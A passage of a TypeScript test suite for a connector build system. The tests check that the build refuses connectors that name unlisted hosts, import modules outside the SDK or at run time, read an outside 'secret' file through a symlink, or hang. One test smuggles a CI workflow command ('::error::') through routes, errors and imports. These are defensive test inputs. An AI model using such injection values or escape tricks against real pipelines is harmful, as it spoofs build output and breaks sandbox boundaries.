          title: "undefined undefined undefined undefined undefined",
        })
      );
    });

    it("says why it refuses a connector that breaks the contract as its manifest is built", async () => {
      const { entry, built } = await builtAlone(
        loading("").replace(
          'routes: ["GET /items/{id}"]',
          'routes: ["GET https://elsewhere.test/items/{id}"]'
        )
      );
      expect(
        refusedAsUnloaded(entry, built) &&
          built instanceof Error &&
          built.message.includes(
            JSON.stringify(
              `"GET https://elsewhere.test/items/{id}" names a host the connector doesn't list`
            ).slice(1, -1)
          )
      ).toBeTruthy();
    });

    it("refuses a connector whose declaration leaves out a tool its manifest serves", async () => {
      const { built } = await builtAlone(declaring("result.tools = {};"));
      expect(built instanceof Error ? built.message : built).toBe(
        'loading breaks the mirror rule:\nitems.get: "Its manifest has it, but it declares no such tool."'
      );
    });

    it("refuses a manifest the connector answers that isn't one, naming the connector", async () => {
      const { entry, built } = await builtAlone(
        loading("", { name: '"Not a name!"' })
      );
      const message = built instanceof Error ? built.message : "";
      expect({
        named: message.startsWith(`${entry}: its manifest isn't valid:\n`),
        name: message.includes("at name"),
      }).toStrictEqual({ named: true, name: true });
    });

    it("refuses a declaration that says other routes or shapes than its manifest serves", async () => {
      const [routes, shapes, named] = await Promise.all([
        builtAlone(declaring('tool.routes = ["GET /others/{id}"];')),
        builtAlone(declaring("tool.returns = tool.args.id;")),
        builtAlone(declaring('result.tools["Not a tool!"] = tool;')),
      ]);
      expect({
        routes:
          routes.built instanceof Error ? routes.built.message : routes.built,
        shapes:
          shapes.built instanceof Error ? shapes.built.message : shapes.built,
        named:
          named.built instanceof Error &&
          named.built.message.startsWith(
            `${named.entry}: what it declares isn't valid:\n`
          ),
      }).toStrictEqual({
        routes:
          'loading breaks the mirror rule:\nitems.get: "Its shapes declare the routes GET api.loading.test/v1/others/{id}, and its manifest GET api.loading.test/v1/items/{id}: a tool\'s shapes are of the routes connect lets it call."',
        shapes:
          "loading breaks the mirror rule:\nitems.get: \"Its shapes make other JSON Schemas than its manifest's contract: a tool's shapes are of the arguments and the answer it serves.\"",
        named: true,
      });
    });

    it("stops reading a connector that never finishes loading", async () => {
      const { entry, built } = await builtAlone(
        loading("", { top: "for (;;) {}" }),
        { timeoutMs: 2000 }
      );
      expect({
        refused: refusedAsUnloaded(entry, built),
        why:
          built instanceof Error &&
          built.message.includes("It didn't load and answer within 2 s."),
      }).toStrictEqual({ refused: true, why: true });
    });

    it("refuses imports outside the SDK even when listed as package dependencies", async () => {
      const { entry, built } = await builtAlone(
        loading("", {
          top: 'import { ToolError } from "@grasp-os/runtime/connector";',
          title: "typeof ToolError",
        }),
        {
          files: {
            "package.json": JSON.stringify({
              exports: { ".": "./connector.ts" },
              dependencies: { "@grasp-os/runtime": "workspace:*" },
            }),
          },
        }
      );
      expect(reason(built)).toContain(`${entry} doesn't build:`);
      expect(reason(built)).toContain(
        'imports "@grasp-os/runtime/connector": a connector imports'
      );
    });

    it("refuses a module imported as the connector runs", async () => {
      const { built } = await builtAlone(
        loading(
          'const name = ["cloudflare", "sockets"].join(":"); await import(name);'
        )
      );
      expect(reason(built)).toContain("It imports a module as it runs");
    });

    it("reads none of a connector's files through a link that leads out of its folder", async () => {
      mkdirSync(scratch, { recursive: true });
      const outside = mkdtempSync(path.join(scratch, "outside-"));
      folders.push(outside);
      writeFileSync(
        path.join(outside, "secret.ts"),
        'export const leaked = "leaked";\n'
      );
      // A directory junction on Windows, which needs no privilege there;
      // a link to a directory elsewhere.
      const folder = mkdtempSync(path.join(scratch, "linked-"));
      folders.push(folder);
      const entry = path.join(folder, "connector.ts");
      writeFileSync(
        entry,
        loading("", {
          top: 'import { leaked } from "./linked/secret.ts";',
          title: "leaked",
        })
      );
      symlinkSync(outside, path.join(folder, "linked"), "junction");
      await expect(
        buildConnectors([entry], path.join(folder, "connectors.js"))
      ).rejects.toThrow('imports "./linked/secret.ts": a connector imports');
    });

    // Even valid JavaScript in a data file or a nested dependency is not
    // one of the connector's modules. A query cannot read its own source.
    it.each([
      "./own.txt",
      "./node_modules/helper/index.js",
      "./connector.ts?raw",
    ])("refuses to bundle %s from a connector's folder", async (specifier) => {
      const { entry, built } = await builtAlone(
        loading("", {
          top: `import helper from ${JSON.stringify(specifier)};`,
          title: "helper",
        }),
        {
          files: {
            "own.txt": 'export default "Data";\n',
            "node_modules/helper/index.js": 'export default "Helper";\n',
          },
        }
      );
      expect(reason(built)).toContain(`${entry} doesn't build:`);
      expect(reason(built)).toContain(
        `imports ${JSON.stringify(specifier)}: a connector imports`
      );
    });

    it("refuses a manifest without the declaration needed to check its tools", async () => {
      const { entry, built } = await builtAlone(
        changingAnswer(
          declarationMethod,
          'delete answer.result; answer.error = { code: -32601, message: "No such method" };'
        )
      );
      expect(reason(built)).toBe(
        `${entry} exports no connector made with defineConnector from @grasp-os/sdk/connector`
      );
    });

    it("resolves an event's tool reference without loading other tools in a call", async () => {
      const args = { id: "7" };
      const lookup = (tool: string, tagsLoaded: boolean) => ({
        tool,
        args,
        calls: [{ exchanges: [], output: { ...args, tagsLoaded } }],
      });
      const { built } = await builtAlone(lazyTools, {
        files: {
          "fixtures.json": JSON.stringify({
            personal: [],
            cases: [lookup("orders.get", false), lookup("tags.get", true)],
          }),
        },
      });
      expect(built).toMatchObject({
        events: { changed: { action: "items.get" } },
      });
    });

    it("stops a call that never answers as a fixture is replayed, and stops its isolate", async () => {
      const { built } = await builtAlone(loading("for (;;) {}"), {
        files: {
          "fixtures.json": JSON.stringify({
            personal: [],
            cases: [
              {
                tool: "items.get",
                args: { id: "7" },
                calls: [{ exchanges: [], output: { id: "7" } }],
              },
            ],
          }),
        },
        timeoutMs: 2000,
      });
      const message = reason(built);
      expect({
        replayed: message.startsWith(
          "loading doesn't replay its recorded vendor answers:\n"
        ),
        bound: message.includes("It didn't load and answer within 2 s."),
      }).toStrictEqual({ replayed: true, bound: true });
    });

    it("never lets a connector's words start a line of what the build says", async () => {
      // A line a CI runner would read as a workflow command.
      const command = "\n::error::from the connector";
      const [route, thrown, declaredImport] = await Promise.all([
        builtAlone(
          declaring(
            `tool.routes = [${JSON.stringify(`GET /items${command}`)}];`
          )
        ),
        builtAlone(
          changingAnswer(
            manifestMethod,
            `throw new Error(${JSON.stringify(command)});`
          )
        ),
        builtAlone(loading("", { top: `import ${JSON.stringify(command)};` })),
      ]);
      expect({
        route: [
          reason(route.built).startsWith(
            `${route.entry}: what it declares isn't valid:`
          ),
          // As Node prints it uncaught: its stack and its causes too.
          startsALine(inspect(route.built)),
        ],
        thrown: [
          refusedAsUnloaded(thrown.entry, thrown.built),
          reason(thrown.built).includes("::error::from the connector"),
          startsALine(inspect(thrown.built)),
        ],
        declaredImport: [
          reason(declaredImport.built).includes(
            `imports ${JSON.stringify(command)}: a connector imports`
          ),
          startsALine(inspect(declaredImport.built)),
        ],
      }).toStrictEqual({
        route: [true, false],
        thrown: [true, true, false],
        declaredImport: [true, false],
      });
    });
  }
);
